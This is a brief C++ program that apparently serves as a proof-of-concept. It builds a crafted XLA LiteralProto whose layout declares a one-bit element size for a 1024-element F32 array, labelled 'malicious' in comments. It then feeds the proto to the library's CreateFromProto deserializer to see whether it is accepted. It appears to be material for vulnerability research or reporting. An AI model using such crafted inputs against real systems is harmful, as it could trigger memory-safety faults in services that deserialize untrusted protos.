#undef NDEBUG
#include <iostream>
#include "xla/literal.h"
#include "xla/shape_util.h"
#include "xla/xla_data.pb.h"
#include "xla/tsl/platform/status.h"
#include "xla/layout_util.h"

using namespace xla;

int main() {
    LiteralProto proto;
    ShapeProto* shape = proto.mutable_shape();
    shape->set_element_type(TUPLE);

    ShapeProto* subshape = shape->add_tuple_shapes();
    subshape->set_element_type(F32);
    subshape->add_dimensions(1024);

    LayoutProto* layout = subshape->mutable_layout();
    layout->set_element_size_in_bits(1); // Malicious size
    layout->add_minor_to_major(0); // Valid layout for R1

    LiteralProto* sub_proto = proto.add_tuple_literals();
    sub_proto->mutable_shape()->CopyFrom(*subshape);
    for (int i = 0; i < 1024; i++) {
        sub_proto->add_f32s(i * 1.0f);
    }

    std::cout << "Running deserialization..." << std::endl;
    // This is the deserialization path
    auto literal_or = MutableLiteralBase::CreateFromProto(proto);
    if (literal_or.ok()) {
        std::cout << "Successfully parsed malicious LiteralProto!" << std::endl;
    } else {
        std::cout << "Failed: " << literal_or.status() << std::endl;
    }
    return 0;
}
